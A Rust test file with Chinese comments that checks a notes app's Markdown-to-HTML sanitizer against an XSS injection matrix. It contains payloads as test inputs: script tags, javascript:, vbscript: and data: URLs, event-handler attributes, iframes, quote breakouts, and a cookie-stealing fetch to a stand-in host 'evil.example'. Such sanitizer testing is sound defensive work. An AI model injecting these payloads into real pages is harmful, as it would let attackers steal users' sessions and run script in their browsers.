//! XSS 注入矩阵（AGENTS.md 第 7 条红线）：Markdown → 安全 HTML 的输出
//! 不得携带任何可执行载荷。
//!
//! 每例都先过结构化校验器 [`assert_no_active_payload`]（输出标签/属性/
//! URL 全量白名单复验），再做针对该向量的定向断言。定向断言只依赖
//! “转义后的输出不会形成可执行结构”，不依赖“原文案必须从文本节点消失”
//! （文本节点里的 `alert(1)` 字样是转义后的惰性文本，无害）。

use kejian_notes::sanitize::{assert_no_active_payload, markdown_to_safe_html};

fn assert_safe(md: &str) -> String {
    let html = markdown_to_safe_html(md, "测试笔记");
    assert_no_active_payload(&html).unwrap_or_else(|e| panic!("{e}\n输入: {md}\n输出: {html}"));
    html
}

#[test]
fn script_tag_is_stripped() {
    let html = assert_safe("<script>alert(1)</script>");
    assert!(!html.contains("<script"));
}

#[test]
fn script_tag_inline_in_paragraph() {
    let html = assert_safe("前文 <script>alert(1)</script> 后文");
    assert!(!html.contains("<script"));
}

#[test]
fn javascript_link_is_neutralized() {
    let html = assert_safe("[x](javascript:alert(1))");
    assert!(!html.to_lowercase().contains("href=\"javascript:"));
    assert!(!html.contains("<a "), "javascript: 链接被剥为纯文本：{html}");
    assert!(html.contains('x'), "链接文本保留");
}

#[test]
fn javascript_link_mixed_case_and_whitespace() {
    for md in ["[x](JaVaScRiPt:alert(1))", "[x](  javascript:alert(1))"] {
        let html = assert_safe(md);
        assert!(!html.to_lowercase().contains("href=\"javascript:"), "输入 {md} → {html}");
        assert!(!html.contains("<a "), "输入 {md} → {html}");
    }
}

#[test]
fn javascript_entity_encoding_attempt_stays_inert() {
    // 实体编码形态：即使被当相对链接放行，`&` 也会被转义成 `&amp;`，
    // 浏览器解码一次后仍是字面 `&colon;`，不会形成 javascript: 协议。
    let html = assert_safe("[x](javascript&colon;alert(1))");
    assert!(!html.to_lowercase().contains("href=\"javascript:"));
    assert!(!html.contains("href=\"javascript&amp;colon;") || html.contains("&amp;colon;"));
}

#[test]
fn img_onerror_is_neutralized() {
    let html = assert_safe("<img onerror=alert(1) src=x>");
    assert!(!html.contains("<img onerror"));
    assert!(!html.contains("onerror=\""));
    // 若仍渲染出 <img>，它只能是白名单属性（src/alt）且有合法 URL。
    if let Some(i) = html.find("<img") {
        let tag = &html[i..i + html[i..].find('>').map(|j| j + 1).unwrap_or(html.len() - i)];
        assert!(!tag.contains("onerror"), "{tag}");
    }
}

#[test]
fn img_markdown_with_onerror_alt() {
    let html = assert_safe("![x\" onerror=\"alert(1)](https://e.com/a.png)");
    assert!(!html.contains("onerror=\""));
    assert!(html.contains("https://e.com/a.png"));
    // alt 中的引号被转义（&quot;），无法逃逸出属性
    assert!(html.contains("&quot;"));
}

#[test]
fn data_url_link_is_neutralized() {
    let html = assert_safe("<a href=\"data:text/html,<script>alert(1)</script>\">d</a>");
    assert!(!html.to_lowercase().contains("href=\"data:"));
    assert!(!html.to_lowercase().contains("src=\"data:"));
    assert!(!html.contains("<script"));
}

#[test]
fn data_url_markdown_image_is_neutralized() {
    let html = assert_safe("![d](data:image/svg+xml;base64,PHN2Zz4=)");
    assert!(!html.to_lowercase().contains("src=\"data:"));
    assert!(!html.contains("<img"));
}

#[test]
fn rich_mixed_math_and_money_guard_stay_safe() {
    let md = "价格 \\$100\\$ 或 $100 $ 不变；行内 $E=mc^2$ 与块级 $$a^2+b^2=c^2$$ 并存，还有 $$$x$$$。";
    let html = assert_safe(md);
    assert!(html.contains("data:image/svg+xml;base64,"), "math svg missing: {html}");
}

#[test]
fn iframe_and_style_are_stripped() {
    let html = assert_safe(
        "<iframe src=\"https://evil.example\"></iframe>\n\n<style>body{display:none}</style>",
    );
    assert!(!html.contains("<iframe"));
    assert!(!html.contains("<style"));
}

#[test]
fn raw_html_block_with_event_handlers_is_stripped() {
    let html = assert_safe("<div onclick=\"alert(1)\"><b>hi</b></div>");
    assert!(!html.contains("<div"));
    assert!(!html.contains("onclick=\""));
}

#[test]
fn nested_and_mixed_injection_matrix() {
    let md = "\
# 安全标题

正常段落 **加粗** [外链](https://example.com/doc) 与 [相对](./other.md)。

<script>
fetch('https://evil.example/?c=' + document.cookie)
</script>

<img src=x onerror=fetch('https://evil.example')>
<a href=\"javascript:alert(1)\">点我</a>
<a href=\"data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==\">数据</a>
<iframe srcdoc=\"<script>alert(1)</script>\"></iframe>
<svg onload=alert(1)></svg>

```html
<script>alert('代码块里也是文本')</script>
```

- 列表项 [bad](javascript:void(0))
- 正常列表项";
    let html = assert_safe(md);
    assert!(html.contains("<h1>安全标题</h1>"));
    assert!(html.contains("https://example.com/doc"));
    assert!(html.contains("./other.md"));
    // 围栏代码内启用语义高亮后，尖括号与标签名仍严格转义，去标签纯文本含 &lt;script&gt;
    let stripped = {
        let mut s = String::with_capacity(html.len());
        let mut in_tag = false;
        for c in html.chars() {
            match c {
                '<' => in_tag = true,
                '>' => in_tag = false,
                _ if !in_tag => s.push(c),
                _ => {}
            }
        }
        s
    };
    assert!(
        stripped.contains("&lt;script&gt;"),
        "代码块内的 script 被转义成文本：{html}"
    );
    assert!(!html.contains("<script"));
    assert!(!html.contains("<iframe"));
    assert!(!html.contains("<svg"));
    assert!(!html.to_lowercase().contains("href=\"javascript:"));
    assert!(!html.to_lowercase().contains("href=\"data:"));
    assert!(!html.to_lowercase().contains("src=\"data:"));
    assert!(html.contains("正常列表项"));
}

#[test]
fn safe_content_renders_normally() {
    let md = "\
# 周报

**重点** *提醒* ~~删除线~~ `inline code`

1. 第一
2. 第二

- [ ] 待办
- [x] 已完成

> 引用一段

```rust
fn main() { println!(\"<hi>\"); }
```

![图](https://example.com/p.png)

| 列 | 值 |
|---|---|
| a | 1 |
";
    let html = assert_safe(md);
    for expect in [
        "<h1>周报</h1>",
        "<strong>重点</strong>",
        "<em>提醒</em>",
        "<del>删除线</del>",
        "<code>inline code</code>",
        "<ol>",
        "<ul>",
        "kejian-task",
        "kejian-done",
        "<blockquote>",
        "<pre class=\"kejian-code\"",
        "<code class=\"hl-code\"",
        "hl-kw",
        "&lt;hi&gt;",
        "<img src=\"https://example.com/p.png\"",
        "<table>",
        "<th", // 表头带 colspan/rowspan 属性（`<th colspan="1" ...>`）
    ] {
        assert!(html.contains(expect), "缺少 {expect}：\n{html}");
    }
}

#[test]
fn html_text_nodes_are_escaped() {
    let html = markdown_to_safe_html("当 a < b && c > d 时 \"引号\" 与 '单引号'", "t");
    assert!(html.contains("&lt;"));
    assert!(html.contains("&amp;"));
    assert!(html.contains("&gt;"));
    assert!(html.contains("&quot;"));
    assert!(html.contains("&#39;"));
    // 转义后输出仍通过结构自检
    assert_no_active_payload(&html).unwrap();
}

#[test]
fn link_attribute_injection_attempts() {
    // 企图用引号闭合 href 属性注入事件
    let html = assert_safe("[x](https://e.com/\" onclick=\"alert(1))");
    assert!(!html.contains("onclick=\""));
}

#[test]
fn vbscript_and_event_handler_matrix() {
    for md in [
        "[x](vbscript:msgbox(1))",
        "<body onload=alert(1)>",
        "<div onmouseover=\"alert(1)\">x</div>",
        "<a href=\"vbscript:msgbox(1)\">v</a>",
        "<form action=\"javascript:alert(1)\"><input onfocus=alert(1)></form>",
    ] {
        let html = assert_safe(md);
        assert!(!html.to_lowercase().contains("href=\"vbscript:"), "输入 {md} → {html}");
        assert!(!html.to_lowercase().contains("src=\"vbscript:"), "输入 {md} → {html}");
    }
}
